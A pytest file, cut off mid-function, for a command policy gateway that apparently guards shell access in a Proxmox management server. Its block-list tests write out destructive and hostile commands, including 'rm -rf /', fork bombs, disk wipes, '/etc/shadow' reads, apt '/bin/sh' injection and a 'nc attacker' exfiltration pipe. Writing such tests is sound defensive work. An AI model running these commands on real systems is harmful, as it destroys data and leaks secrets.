"""Tests for the command and high-risk operation policy gateway."""

from __future__ import annotations

from typing import Any

import pytest

from proxmox_mcp.config.models import CommandPolicyConfig
from proxmox_mcp.security.command_policy import (
    KEY_MANAGEMENT_OPERATION,
    CommandPolicyGate,
)


def _gate(**overrides: Any) -> CommandPolicyGate:
    return CommandPolicyGate(CommandPolicyConfig(**overrides))


def test_command_approval_token_match_allows():
    gate = _gate(
        mode="audit_only",
        require_approval_token=True,
        approval_token="s3cret-token",
    )

    decision = gate.evaluate("uname -a", approval_token="s3cret-token")

    assert decision.allowed is True


@pytest.mark.parametrize(
    "supplied",
    [
        None,
        "",
        "wrong",
        "s3cret-toke",   # prefix
        "s3cret-token!", # suffix
    ],
)
def test_command_approval_token_mismatch_denies(supplied):
    gate = _gate(
        mode="audit_only",
        require_approval_token=True,
        approval_token="s3cret-token",
    )

    decision = gate.evaluate("uname -a", approval_token=supplied)

    assert decision.allowed is False
    assert decision.code == "CMD_POLICY_APPROVAL_REQUIRED"


def test_command_approval_token_not_configured_denies():
    gate = _gate(
        mode="audit_only",
        require_approval_token=True,
        approval_token=None,
    )

    decision = gate.evaluate("uname -a", approval_token="anything")

    assert decision.allowed is False
    assert decision.code == "CMD_POLICY_APPROVAL_NOT_CONFIGURED"


def test_high_risk_operation_token_match_allows():
    gate = _gate(
        high_risk_mode="enforce",
        high_risk_require_approval_token=True,
        high_risk_approval_token="approve-me",
    )

    decision = gate.evaluate_operation("delete_vm", approval_token="approve-me")

    assert decision.allowed is True


@pytest.mark.parametrize(
    "supplied",
    [
        None,
        "",
        "wrong",
        "approve-m",
        "approve-me ",
    ],
)
def test_high_risk_operation_token_mismatch_denies(supplied):
    gate = _gate(
        high_risk_mode="enforce",
        high_risk_require_approval_token=True,
        high_risk_approval_token="approve-me",
    )

    decision = gate.evaluate_operation("delete_vm", approval_token=supplied)

    assert decision.allowed is False
    assert decision.code == "OP_POLICY_APPROVAL_REQUIRED"


def test_high_risk_operation_falls_back_to_command_token():
    """When high_risk_approval_token is None, the command-level approval_token applies."""
    gate = _gate(
        high_risk_mode="enforce",
        approval_token="cmd-token",
        high_risk_require_approval_token=True,
        high_risk_approval_token=None,
    )

    assert gate.evaluate_operation("delete_vm", approval_token="cmd-token").allowed is True
    assert gate.evaluate_operation("delete_vm", approval_token="other").allowed is False


def test_deny_all_mode_fails_closed_even_for_default_allowlisted_commands():
    gate = _gate(mode="deny_all")
    decision = gate.evaluate("lsblk")
    assert decision.allowed is False
    assert decision.code == "CMD_POLICY_NOT_ALLOWLISTED"


def test_verbatim_multiline_allowlist_entry_respects_metachar_guard():
    gate = _gate(mode="allowlist", allow_patterns=["id\nwhoami\n", "id\nwhoami\n; id"])
    allowed = gate.evaluate("id\nwhoami\n")
    assert allowed.allowed is True
    assert allowed.code == "CMD_POLICY_ALLOW"
    blocked = gate.evaluate("id\nwhoami\n; id")
    assert blocked.allowed is False
    assert blocked.code == "CMD_POLICY_SHELL_METACHAR"


def test_default_policy_counts_and_high_risk_defaults():
    cfg = CommandPolicyConfig()
    assert len(cfg.allow_patterns) == 20
    assert len(cfg.deny_patterns) == 26
    for op in (
        "update_vm_resources",
        "execute_node_command",
        "pbs_verify_datastore",
        "pbs_scrub_zfs",
        "upgrade_apt_packages",
        "restart_node_service",
        "resize_vm_disk",
        "resize_container_disk",
    ):
        assert op in cfg.high_risk_operations


@pytest.mark.parametrize(
    "command",
    [
        "lsblk",
        "lsblk -f",
        "df",
        "df -h",
        "growpart /dev/sda 1",
        "resize2fs /dev/sda1",
        "xfs_growfs /",
        "systemctl status",
        "systemctl status nginx",
        "ip a",
        "ip route show",
        "ss -tulpn",
        "findmnt",
        "findmnt /",
        "parted -l",
        "parted /dev/sda print",
    ],
)
def test_default_allowlist_permits_diagnostic_and_disk_commands(command):
    gate = _gate(mode="allowlist")
    decision = gate.evaluate(command)
    assert decision.allowed is True
    assert decision.code == "CMD_POLICY_ALLOW"


@pytest.mark.parametrize(
    "command,expected_code",
    [
        ("rm -rf /", "CMD_POLICY_DENY_PATTERN"),
        ("lsblk; rm -rf /", "CMD_POLICY_DENY_PATTERN"),
        ("df -h && rm -rf /", "CMD_POLICY_DENY_PATTERN"),
        (":(){:|:&};:", "CMD_POLICY_DENY_PATTERN"),
        ("rm -rf /etc", "CMD_POLICY_DENY_PATTERN"),
    ],
)
def test_default_policy_blocks_destructive_commands_and_chained_exploits(command, expected_code):
    gate = _gate(mode="allowlist")
    decision = gate.evaluate(command)
    assert decision.allowed is False
    assert decision.code == expected_code


@pytest.mark.parametrize(
    "command",
    [
        "whoami",
        "curl https://example.com",
        "cat /etc/shadow",
        "lsblkfoo",
        "dffoo",
        "growpartfoo /dev/sda 1",
    ],
)
def test_default_policy_blocks_unlisted_commands_and_prefixes(command):
    gate = _gate(mode="allowlist")
    decision = gate.evaluate(command)
    assert decision.allowed is False
    assert decision.code == "CMD_POLICY_NOT_ALLOWLISTED"


@pytest.mark.parametrize(
    "command",
    [
        "zpool status",
        "zpool status rpool",
        "zpool list -H",
        "zpool iostat -v",
        "zpool get health rpool",
        "zpool scrub rpool",
        "smartctl -a /dev/nvme0n1",
        "smartctl -H /dev/sda",
        "smartctl --scan",
        "zramctl",
        "zramctl --output NAME,DISKSIZE,DATA,COMPR",
        "sysctl -a",
        "sysctl vm.swappiness",
        "apt update",
        "apt list --upgradable",
        "apt-get update",
        "apt-get dist-upgrade -y",
        "apt-get check",
        "apt-get show python3-cryptography",
        "apt-cache policy proxmox-ve",
        "apt-cache policy openssh-server",
        "du -h --max-depth=2 -x /",
        "du -sh /data /media /mnt /opt /srv /var /home /root",
        "du -h -d 2 /var",
        "ls -la /",
        "ls -lh /var/log",
        "journalctl -u hermes-core --since '12 hours ago' --no-pager -n 100",
        "journalctl -b -p err --no-pager -n 50",
        "journalctl -b -1 --no-pager -n 50",
        "journalctl --boot=0",
        "journalctl --since=-1h",
        'journalctl --since "2026-11-25 00:00:00" --until "2026-11-26 00:00:00" --no-pager',
        "apt-get update -qy",
        "apt-get dist-upgrade --no-install-recommends",
    ],
)
def test_command_policy_allows_all_default_diagnostic_and_maintenance_commands(command):
    gate = _gate(mode="allowlist")
    decision = gate.evaluate(command)
    assert decision.allowed is True
    assert decision.code == "CMD_POLICY_ALLOW"


@pytest.mark.parametrize(
    "command,expected_code",
    [
        ("zpool destroy rpool", "CMD_POLICY_DENY_PATTERN"),
        ("zpool export rpool", "CMD_POLICY_DENY_PATTERN"),
        ("zpool scrub -s rpool", "CMD_POLICY_DENY_PATTERN"),
        ("apt remove nginx", "CMD_POLICY_DENY_PATTERN"),
        ("apt-get purge curl", "CMD_POLICY_DENY_PATTERN"),
        ("apt-get upgrade -y", "CMD_POLICY_DENY_PATTERN"),
        ("apt upgrade", "CMD_POLICY_DENY_PATTERN"),
        ("apt-get update -o APT::Update::Pre-Invoke::=/bin/sh", "CMD_POLICY_DENY_PATTERN"),
        ("apt-get dist-upgrade -oDpkg::Options::=--force-confold", "CMD_POLICY_DENY_PATTERN"),
        ("apt-get update -qo APT::Update::Pre-Invoke::=/bin/sh", "CMD_POLICY_DENY_PATTERN"),
        ("apt-get dist-upgrade -yoDpkg::Options::=--force-confold", "CMD_POLICY_DENY_PATTERN"),
        ("apt-get update -c/tmp/apt.conf", "CMD_POLICY_DENY_PATTERN"),
        ("apt-get update -qc /tmp/apt.conf", "CMD_POLICY_DENY_PATTERN"),
        ("apt-cache policy -c /tmp/apt.conf", "CMD_POLICY_DENY_PATTERN"),
        ("apt-cache policy -c/tmp/apt.conf", "CMD_POLICY_DENY_PATTERN"),
        ("apt-cache policy -yc/tmp/apt.conf", "CMD_POLICY_DENY_PATTERN"),
        ("apt-get update --option=APT::Update::Pre-Invoke::=/bin/sh", "CMD_POLICY_DENY_PATTERN"),
        ("apt-get update --config-file /tmp/apt.conf", "CMD_POLICY_DENY_PATTERN"),
        ("sysctl -w vm.swappiness=10", "CMD_POLICY_DENY_PATTERN"),
        ("sysctl --system", "CMD_POLICY_DENY_PATTERN"),
        ("zramctl --reset /dev/zram0", "CMD_POLICY_DENY_PATTERN"),
        ("journalctl --vacuum-size=10M", "CMD_POLICY_DENY_PATTERN"),
        ("journalctl --rotate", "CMD_POLICY_DENY_PATTERN"),
        ("journalctl --flush", "CMD_POLICY_DENY_PATTERN"),
        ("journalctl --smart-relinquish-var", "CMD_POLICY_DENY_PATTERN"),
        ("journalctl -b --smart-relinquish-var", "CMD_POLICY_DENY_PATTERN"),
        ("lsblk & id", "CMD_POLICY_SHELL_METACHAR"),
        ("df & reboot", "CMD_POLICY_DENY_PATTERN"),
        ("systemctl status nginx | cat", "CMD_POLICY_SHELL_METACHAR"),
        ("zpool status ; id", "CMD_POLICY_SHELL_METACHAR"),
        ("zpool status; id", "CMD_POLICY_NOT_ALLOWLISTED"),
        ("zpool status && reboot", "CMD_POLICY_DENY_PATTERN"),
        ("apt update `id`", "CMD_POLICY_SHELL_METACHAR"),
        ("df -h > /tmp/out", "CMD_POLICY_SHELL_METACHAR"),
        ("df -h < /etc/shadow", "CMD_POLICY_SHELL_METACHAR"),
        ("lsblk ${IFS} /dev/sda", "CMD_POLICY_SHELL_METACHAR"),
        ("lsblk {a,b}", "CMD_POLICY_SHELL_METACHAR"),
        ("journalctl --since '12 {hours}'", "CMD_POLICY_SHELL_METACHAR"),
        ("lsblk\nid", "CMD_POLICY_SHELL_METACHAR"),
        ("smartctl -H /dev/sda\rid", "CMD_POLICY_SHELL_METACHAR"),
        ("sysctl -a | nc attacker 1234", "CMD_POLICY_NOT_ALLOWLISTED"),
        ("smartctl -a $(whoami)", "CMD_POLICY_NOT_ALLOWLISTED"),
        ("zramctl -rb /dev/zram0", "CMD_POLICY_NOT_ALLOWLISTED"),
        ("smartctl -s standby,now /dev/sda", "CMD_POLICY_NOT_ALLOWLISTED"),
        ("zpool scrub -p", "CMD_POLICY_NOT_ALLOWLISTED"),
        ("{rm,-rf,/}", "CMD_POLICY_NOT_ALLOWLISTED"),
    ],
)
def test_command_policy_blocks_destructive_subcommands_and_shell_chaining(command, expected_code):
    gate = _gate(mode="allowlist")
    decision = gate.evaluate(command)
    assert decision.allowed is False
    assert decision.code == expected_code


@pytest.mark.parametrize(
    "command",
    [
        "du --files0-from=/etc/shadow",
        "du --files0-from /etc/shadow",
        "du -X /etc/shadow",
        "du -H /var",
        "du -D 2",
        "ls -R /",
        "ls -L /etc",
        "ls --quoting-style shell /",
        'ls --format "{{.Names}}"',
        "journalctl --file=/var/log/syslog",
        "journalctl -u x | grep y",
        "journalctl -b --follow",
        "journalctl -b -f",
        "journalctl -b --verify",
        "journalctl -N 100",
        "journalctl -u --follow",
        "journalctl --since --follow",
        "fstrim -v /",
    ],
)
def test_default_policy_blocks_unsafe_du_ls_journalctl_flags(command):
    gate = _gate(mode="allowlist")
    decision = gate.evaluate(command)
    assert decision.allowed is False
    assert decision.code == "CMD_POLICY_NOT_ALLOWLISTED"


@pytest.mark.parametrize(
    "command",
    [
        "docker ps",
        'docker ps --format "{{.Names}} {{.Image}}"',
        "docker ps --format '{{.Names}}: {{.Status}}'",
        'docker ps --format="{{ .Names }}"',
    ],
)
def test_docker_format_go_templates_allowed(command):
    gate = _gate(mode="allowlist", allow_patterns=[r"^docker\s+(ps|images)(?:\s+.*)?$"])
    decision = gate.evaluate(command, full_match_allow_patterns=False)
    assert decision.allowed is True
    assert decision.code == "CMD_POLICY_ALLOW"


@pytest.mark.parametrize(
    "command",
    [
        'docker ps --format "{{.Names}}"; rm -rf /',
        'docker ps --format "$(id)"',
        'docker ps --format "${IFS}"',
        'docker ps --format "{{.Names}} {rm,-rf,/}"',
        "docker ps --format {{.Names}}",
        'docker ps --format "{{.Names}}" | grep x',
        'docker ps --format "foo\\" ; id"',
        r'docker ps --format "table {{.Names}}\t{{.Status}}"',
        'docker ps --x--format "{{.Names}}"',
        'ls --format "{{.Names}}"',
        "{rm,-rf,/}",
    ],
)
def test_docker_format_bypasses_blocked_as_shell_metachar(command):
    patterns = [r"^docker\s+(ps|images)(?:\s+.*)?$", r"^ls\s+.*$", r"^\{.*$"]
    # Empty deny_patterns ensures "; rm -rf /" exercises the metachar gate directly.
    gate = _gate(mode="allowlist", allow_patterns=patterns, deny_patterns=[])
    decision = gate.evaluate(command)
    assert decision.allowed is False
    assert decision.code == "CMD_POLICY_SHELL_METACHAR"


@pytest.mark.parametrize(
    "op",
    [
        "pbs_verify_datastore",
        "pbs_scrub_zfs",
        "upgrade_apt_packages",
        "restart_node_service",
        "resize_vm_disk",
        "resize_container_disk",
        "execute_node_command",
    ],
)
def test_high_risk_custom_operations_require_token(op):
    gate = _gate(
        high_risk_mode="enforce",
        high_risk_require_approval_token=True,
        high_risk_approval_token="custom-token",
    )
    assert gate.evaluate_operation(op, approval_token="wrong").allowed is False
    assert gate.evaluate_operation(op, approval_token="custom-token").allowed is True


@pytest.mark.parametrize("high_risk_mode", ["disabled", "audit_only", "enforce"])
def test_key_management_operation_requires_approval_or_enforced_token(high_risk_mode):
    gate = _gate(
        high_risk_mode=high_risk_mode,
        high_risk_require_approval_token=False,
        high_risk_operations=[],
    )
    decision = gate.evaluate_operation(KEY_MANAGEMENT_OPERATION)
    assert decision.allowed is False
    assert decision.code == "OP_POLICY_KEY_MANAGEMENT_APPROVAL_REQUIRED"


def test_loader_preserves_default_command_policy_patterns(monkeypatch):
    from proxmox_mcp.config.loader import load_config

    monkeypatch.delenv("COMMAND_POLICY_ALLOW_PATTERNS", raising=False)
    monkeypatch.delenv("COMMAND_POLICY_DENY_PATTERNS", raising=False)
    monkeypatch.delenv("COMMAND_POLICY_HIGH_RISK_OPERATIONS", raising=False)
    monkeypatch.setenv("PROXMOX_HOST", "127.0.0.1")
    monkeypatch.setenv("PROXMOX_USER", "root@pam")
    monkeypatch.setenv("PROXMOX_TOKEN_NAME", "tok")
    monkeypatch.setenv("PROXMOX_TOKEN_VALUE", "val")
    cfg = load_config("/nonexistent/proxmox-config.json")
    assert len(cfg.command_policy.allow_patterns) == 20
    assert any("zpool" in p for p in cfg.command_policy.allow_patterns)
    assert "pbs_verify_datastore" in cfg.command_policy.high_risk_operations


def test_loader_respects_custom_allow_patterns_env(monkeypatch):
    from proxmox_mcp.config.loader import load_config

    monkeypatch.setenv("COMMAND_POLICY_ALLOW_PATTERNS", "^uname$,^id$")
    monkeypatch.setenv("PROXMOX_HOST", "127.0.0.1")
    monkeypatch.setenv("PROXMOX_USER", "root@pam")
    monkeypatch.setenv("PROXMOX_TOKEN_NAME", "tok")
    monkeypatch.setenv("PROXMOX_TOKEN_VALUE", "val")
    cfg = load_config("/nonexistent/proxmox-config.json")
    assert cfg.command_policy.allow_patterns == ["^uname$", "^id$"]


@pytest.mark.parametrize(
    "command",
    [
        "hostname && ip route get 192.168.88.151",
        "curl -sSI http://192.168.88.151:8080/health",
        "cp -a /opt/stacks/tsbridge/tsbridge.toml /tmp/bak",
        "docker ps | grep tsbridge",
        "docker compose restart",
        "docker compose down",
        "docker exec -it app sh -c 'ls'",
        "rm -rf /tmp/build",
        "rm -rf /opt/stacks/app/dist",
        "rm -rf ./dist",
        "apt-get update && curl -o /tmp/a http://x",
        "apt-get -t bookworm dist-upgrade -y",
        'grep "reboot" /var/log/syslog',
        "echo 'shutdown'",
        "fdisk -l",
        "fdisk -lu /dev/sda",
        "sfdisk -d /dev/sda",
        "dd if=/dev/urandom of=/dev/null",
        "systemctl status nginx",
        "systemctl restart caddy",
    ],
)
def test_denylist_mode_allows_fluid_operational_commands(command):
    gate = _gate(mode="denylist")
    decision = gate.evaluate(command)
    assert decision.allowed is True
    assert decision.code == "CMD_POLICY_ALLOW"


@pytest.mark.parametrize(
    "command",
    [
        'bash -c "rm -rf /"',
        "sh -c 'sudo reboot'",
        r"\rm -rf /",
        "rm --no-preserve-root /tmp/x",
        "rm / -rf",
        "rm /etc -rf",
        "rm -rf //etc",
        "rm -rf /etc/.",
        "rm -rf /tmp/..",
        "rm -rf /audit-placeholder",
        ":() { : | : & }; :",
        "mkfs.ext4 /dev/sdb1",
        "mke2fs /dev/sdb1",
        "wipefs -a /dev/sdb",
        "blkdiscard /dev/nvme0n1",
        "dd if=/dev/zero > /dev/sda",
        "dd if=/dev/zero of=//dev/sda",
        "parted /dev/sda mklabel gpt",
        "fdisk -L /dev/sda",
        "fdisk -u /dev/sda",
        "sfdisk /dev/sda",
        "sgdisk --zap /dev/sda",
        "sgdisk -d1 /dev/sda",
        "shred //dev/sda",
        "init 0",
        "telinit 6",
        "systemctl stop nginx sshd",
        "systemctl disable --now ssh.socket",
        "systemctl isolate runlevel0.target",
        "systemctl kexec",
        "ip -4 addr flush",
        "ip l set eth0 down",
        "iptables -F",
        "nft flush ruleset",
        "zpool destroy rpool",
        "zpool scrub -s rpool",
        "zfs destroy rpool/data",
        "lvremove -f vg/lv",
        "vgremove vg",
        "pvremove /dev/sdb",
        "docker system prune -af",
        "docker volume rm data",
        "docker compose down -v",
        "docker compose --compatibility down -v",
        "docker compose --ansi never down --volumes",
        "bash -lc \"reboot\"",
        "sh -ec poweroff",
        "sh -c\"reboot\"",
        "docker-compose down --volumes",
        "apt-get -t bookworm upgrade",
        "apt-get purge nginx",
        "apt-get update -qo APT::Update::Pre-Invoke::=/bin/sh",
        "sysctl vm.swappiness=10",
        "sysctl --load /etc/sysctl.conf",
        "sysctl -p/etc/sysctl.conf",
        "zramctl --reset /dev/zram0",
        "journalctl --vacuum-size=10M",
        "if true; then reboot; fi",
        "env -i reboot",
        "sudo -u root reboot",
    ],
)
def test_denylist_mode_blocks_all_26_patterns_and_bypasses(command):
    gate = _gate(mode="denylist")
    decision = gate.evaluate(command)
    assert decision.allowed is False
    assert decision.code == "CMD_POLICY_DENY_PATTERN"


def test_denylist_mode_with_approval_token():
    gate = _gate(
        mode="denylist",
        require_approval_token=True,
        approval_token="top-secret",
    )
    assert gate.evaluate("docker ps").code == "CMD_POLICY_APPROVAL_REQUIRED"
    assert gate.evaluate("docker ps", approval_token="top-secret").code == "CMD_POLICY_ALLOW"


@pytest.mark.parametrize(
    "command",
    [
        "sudo " + "-u " * 40 + "echo",
        "apt-get " + "-t " * 40 + "update",
        "docker compose " + "--file=a " * 30 + "up",
        "docker compose " + "down " * 40 + "x",
        "rm -f " + "-x " * 40 + "/tmp/ok",
    ],
)
def test_default_deny_patterns_are_linear_against_redos(command):
    import time

    gate = _gate(mode="denylist")
    start = time.monotonic()
    decision = gate.evaluate(command)
    elapsed = time.monotonic() - start
    assert elapsed < 0.1
    assert decision.allowed is True


@pytest.mark.parametrize(
    "command",
    [
        "qm stop 110",
        "qm agent 110 shutdown",
        "qm guest exec 110 -- id",
        "qm unlink 110",
        "qm template 110",
        "qmrestore backup.vma 110",
        "pvesm free local:vm-110-disk-0",
        "pct exec 110 -- id",
        "ha-manager remove vm:110",
        "pvesh delete /nodes/pve1/qemu/110",
        "pvesh set /cluster/ha/resources/vm:110",
        "pvesh create /nodes/pve1/vzdump --vmid 100,110 --mode stop",
        "pvesh create /nodes/pve1/vzdump --mode suspend --vmid 100,110",
        "vzdump --all --mode=suspend",
        "vzdump --mode stop 110",
        "rm /etc/pve/qemu-server/110.conf",
        "rm /etc/pve/nodes/pve1/lxc/110.conf",
        "qm status 110; qm stop 110",
    ],
)
def test_protected_host_command_guards_block_even_with_empty_deny_patterns(command):
    gate = _gate(mode="denylist", deny_patterns=[], protected_vmids=[110])
    decision = gate.evaluate(command)
    assert decision.allowed is False
    assert decision.code == "PROTECTED_VMID_DENIED"


@pytest.mark.parametrize(
    "command",
    [
        "qm status 110",
        "qm config 110",
        "pct status 110",
        "qm stop 1100",
        "pvesh delete /nodes/pve1/qemu/1100",
        "vzdump 110 --mode snapshot",
    ],
)
def test_protected_host_command_guards_allow_readonly_and_non_matching_vmids(command):
    gate = _gate(mode="denylist", deny_patterns=[], protected_vmids=[110])
    decision = gate.evaluate(command)
    assert decision.allowed is True
    assert decision.code == "CMD_POLICY_ALLOW"


def test_command_policy_config_validators_and_dedup():
    cfg = CommandPolicyConfig(
        protected_vmids=[110, "0110", " 120 ", 110],
        protected_names=[" Romm ", "romm", "Media-Core"],
    )
    assert cfg.protected_vmids == [110, 120]
    assert cfg.protected_names == ["romm", "media-core"]

    for bad_vmids in ([True], [0], [-1], ["abc"], [1.5], "110"):
        with pytest.raises(ValueError):
            CommandPolicyConfig(protected_vmids=bad_vmids)

    with pytest.raises(ValueError):
        CommandPolicyConfig(protected_names=["   "])


def test_loader_protected_guest_env_vars(monkeypatch):
    from proxmox_mcp.config.loader import load_config

    monkeypatch.setenv("PROXMOX_HOST", "127.0.0.1")
    monkeypatch.setenv("PROXMOX_USER", "root@pam")
    monkeypatch.setenv("PROXMOX_TOKEN_NAME", "tok")
    monkeypatch.setenv("PROXMOX_TOKEN_VALUE", "val")

    monkeypatch.setenv("COMMAND_POLICY_PROTECTED_VMIDS", "  ,  ")
    monkeypatch.setenv("COMMAND_POLICY_PROTECTED_NAMES", "")
    empty_cfg = load_config("/nonexistent/proxmox-config.json")
    assert empty_cfg.command_policy.protected_vmids == []
    assert empty_cfg.command_policy.protected_names == []

    monkeypatch.setenv("COMMAND_POLICY_PROTECTED_VMIDS", "110, 120")
    monkeypatch.setenv("COMMAND_POLICY_PROTECTED_NAMES", "ROMM, Core")
    cfg = load_config("/nonexistent/proxmox-config.json")
    assert cfg.command_policy.protected_vmids == [110, 120]
    assert cfg.command_policy.protected_names == ["romm", "core"]

    monkeypatch.setenv("COMMAND_POLICY_PROTECTED_VMIDS", "not-a-vmid")
    with pytest.raises(ValueError):
        load_config("/nonexistent/proxmox-config.json")


def test_canonicalize_vmid_extract_volid_and_effective_policy():
    from proxmox_mcp.security.command_policy import (
        canonicalize_vmid,
        effective_command_policy,
        extract_vmids_from_volid,
    )

    assert canonicalize_vmid(110) == 110
    assert canonicalize_vmid("0110") == 110
    assert canonicalize_vmid(True) is None
    assert canonicalize_vmid(0) is None
    assert canonicalize_vmid(-5) is None
    assert canonicalize_vmid("0") is None
    assert canonicalize_vmid("110a") is None
    assert canonicalize_vmid(None) is None

    assert extract_vmids_from_volid("local:backup/vzdump-qemu-0110-2026_01_01.vma.zst") == [110]
    assert extract_vmids_from_volid("local-zfs:vm-110-disk-0") == [110]
    assert extract_vmids_from_volid("local-zfs:subvol-110-disk-1") == [110]
    assert extract_vmids_from_volid("pbs:backup/ct/110/2026-01-01T00:00:00Z") == [110]
    assert extract_vmids_from_volid("local:backup/vzdump-lxc-110-2026_01_01.tar.zst") == [110]
    assert extract_vmids_from_volid("local:iso/debian-20260101.iso") == []
    assert extract_vmids_from_volid("local:vm-1100-disk-0") == [1100]
    assert extract_vmids_from_volid("") == []
    assert extract_vmids_from_volid(None) == []
    assert extract_vmids_from_volid("vzdump-qemu-110:vm-110-disk-0") == [110]

    base = CommandPolicyConfig(protected_vmids=[110], protected_names=["romm"])
    assert effective_command_policy(base, None) is base
    override = CommandPolicyConfig(mode="denylist", protected_vmids=[110, 120], protected_names=["core"])
    merged = effective_command_policy(base, override)
    assert merged.mode == "denylist"
    assert merged.protected_vmids == [110, 120]
    assert merged.protected_names == ["romm", "core"]


def test_tooling_result_status_marks_protected_vmid_as_denied():
    from proxmox_mcp.models.tooling import ToolResult, result_status

    denied = ToolResult(success=False, code="PROTECTED_VMID_DENIED", message="blocked")
    assert result_status(denied) == "denied"


def test_command_policy_audit_logging_never_leaks_approval_token(caplog):
    import logging

    caplog.set_level(logging.INFO, logger="proxmox-mcp.command_policy")
    gate = _gate(
        mode="denylist",
        require_approval_token=True,
        approval_token="super-secret-xyz",
        protected_vmids=[110],
    )
    assert gate.evaluate("docker ps", approval_token="wrong-secret").code == "CMD_POLICY_APPROVAL_REQUIRED"
    assert gate.evaluate("docker ps", approval_token="super-secret-xyz").code == "CMD_POLICY_ALLOW"
    assert gate.evaluate("qm stop 110", approval_token="super-secret-xyz").code == "PROTECTED_VMID_DENIED"
    assert gate.evaluate("docker system prune -f", approval_token="super-secret-xyz").code == "CMD_POLICY_DENY_PATTERN"
    assert gate.evaluate("   ").code == "CMD_POLICY_EMPTY"
    long_cmd = "echo " + ("a" * 250) + "\nline2"
    assert gate.evaluate(long_cmd, approval_token="super-secret-xyz").code == "CMD_POLICY_ALLOW"

    joined = "\n".join(rec.getMessage() for rec in caplog.records)
    assert "CMD_POLICY_APPROVAL_REQUIRED" in joined
    assert "CMD_POLICY_ALLOW" in joined
    assert "PROTECTED_VMID_DENIED" in joined
    assert "CMD_POLICY_DENY_PATTERN" in joined
    assert "super-secret-xyz" not in joined
    assert "wrong-secret" not in joined
    assert "..." in joined


def test_evaluate_protected_target_all_input_shapes():
    gate = _gate(protected_vmids=[110], protected_names=["romm"])

    assert gate.has_protected_guests is True
    assert gate.evaluate_protected_target(vmids=["100,110"]).code == "PROTECTED_VMID_DENIED"
    assert gate.evaluate_protected_target(vmids=[[100, 110]]).code == "PROTECTED_VMID_DENIED"
    assert gate.evaluate_protected_target(vmids=[110]).code == "PROTECTED_VMID_DENIED"
    assert gate.evaluate_protected_target(vmids=[100, "bad"]).allowed is True
    assert gate.evaluate_protected_target(names=["  ROMM "]).code == "PROTECTED_VMID_DENIED"
    assert gate.evaluate_protected_target(names=[None, "other"]).allowed is True
    assert gate.evaluate_protected_target(volids=["local-zfs:vm-110-disk-0"]).code == "PROTECTED_VMID_DENIED"
    assert gate.evaluate_protected_target(volids=["local-zfs:vm-200-disk-0"]).allowed is True
    assert gate.evaluate_protected_target(selector="pve1:110").code == "PROTECTED_VMID_DENIED"
    assert gate.evaluate_protected_target(selector="pve1/ROMM").code == "PROTECTED_VMID_DENIED"
    assert gate.evaluate_protected_target(selector="110").code == "PROTECTED_VMID_DENIED"
    assert gate.evaluate_protected_target(selector="romm").code == "PROTECTED_VMID_DENIED"
    assert gate.evaluate_protected_target(selector=" , pve1:200, other ").allowed is True
    assert gate.evaluate_protected_target(selector="pve1:").allowed is True
    assert gate.evaluate_protected_target(selector="").allowed is True
    assert _gate().has_protected_guests is False


def test_extract_job_targets_and_fail_closed_retry_spec():
    from proxmox_mcp.security.command_policy import ProtectedGuestError, extract_job_targets

    tool, vmids, names, volids, selector, safe_snap = extract_job_targets(
        {
            "tool_name": "create_backup",
            "metadata": {"vmid": 100, "mode": "stop", "selector": "pve1:100"},
            "retry_spec": {
                "params": {
                    "mode": "snapshot",
                    "vmids": ["200", "201"],
                    "request": {"target_vmid": 202, "name": "guest"},
                    "vm_config": {"volid": "local-zfs:vm-203-disk-0"},
                    "ct_config": {"hostname": "ct-host"},
                    "clone_payload": {"newid": 204},
                }
            },
        }
    )
    assert tool == "create_backup"
    assert vmids == [100, "200", "201", 202, 204]
    assert names == ["guest", "ct-host"]
    assert volids == ["local-zfs:vm-203-disk-0"]
    assert selector == "pve1:100"
    assert safe_snap is True

    _, _, _, _, _, not_safe = extract_job_targets(
        {"tool_name": "create_backup", "metadata": {"all": True}}
    )
    assert not_safe is False

    _, _, _, _, _, plain = extract_job_targets({"tool_name": "delete_vm", "retry_spec": None})
    assert plain is False
    _, _, _, _, _, plain_no_nested = extract_job_targets({"tool_name": "delete_vm", "retry_spec": {"params": {"vmid": 100}}})
    assert plain_no_nested is False
    _, _, _, _, _, plain_empty_spec = extract_job_targets({"tool_name": "delete_vm", "retry_spec": {}})
    assert plain_empty_spec is False

    with pytest.raises(ProtectedGuestError):
        extract_job_targets({"tool_name": "delete_vm", "retry_spec": "corrupt"})

    with pytest.raises(ProtectedGuestError):
        extract_job_targets({"tool_name": "delete_vm", "retry_spec": {"params": ["bad"]}})


class _FakeStorageContent:
    def __init__(self, result: Any = None, exc: Exception | None = None):
        self._result = result
        self._exc = exc

    def get(self) -> Any:
        if self._exc is not None:
            raise self._exc
        return self._result


class _FakeStorage:
    def __init__(self, content: _FakeStorageContent):
        self.content = content


class _FakeNode:
    def __init__(self, content: _FakeStorageContent):
        self._content = content

    def storage(self, _name: str) -> _FakeStorage:
        return _FakeStorage(self._content)


class _FakeClusterResources:
    def __init__(self, result: Any = None, exc: Exception | None = None):
        self._result = result
        self._exc = exc
        self.calls = 0

    def get(self, **_kwargs: Any) -> Any:
        self.calls += 1
        if self._exc is not None:
            raise self._exc
        return self._result


class _FakeCluster:
    def __init__(self, resources: _FakeClusterResources):
        self.resources = resources


class _FakeProxmoxAPI:
    def __init__(self, resources: Any = None, res_exc: Exception | None = None, content: Any = None, content_exc: Exception | None = None):
        self.cluster = _FakeCluster(_FakeClusterResources(resources, res_exc))
        self._content = _FakeStorageContent(content, content_exc)

    def nodes(self, _name: str) -> _FakeNode:
        return _FakeNode(self._content)


def test_enforce_protected_guest_policy_covers_static_and_dynamic_paths():
    from proxmox_mcp.security.command_policy import (
        ProtectedGuestError,
        enforce_protected_guest_policy,
        enforce_protected_job_policy,
    )

    ro = {"get_vms"}
    empty_gate = _gate()
    enforce_protected_guest_policy(empty_gate, "delete_vm", {"vmid": 110}, read_only_tools=ro, target_service="PVE")

    gate = _gate(protected_vmids=[110], protected_names=["romm"])
    enforce_protected_guest_policy(gate, "get_vms", {"vmid": 110}, read_only_tools=ro, target_service="PVE")
    enforce_protected_guest_policy(
        gate, "create_backup", {"vmid": 110, "mode": "snapshot", "all": False}, read_only_tools=ro, target_service="PVE"
    )
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            gate, "create_backup", {"mode": "stop", "all": True}, read_only_tools=ro, target_service="PVE"
        )
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            gate, "create_backup", {"mode": "snapshot", "all": True}, read_only_tools=ro, target_service="PVE"
        )
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
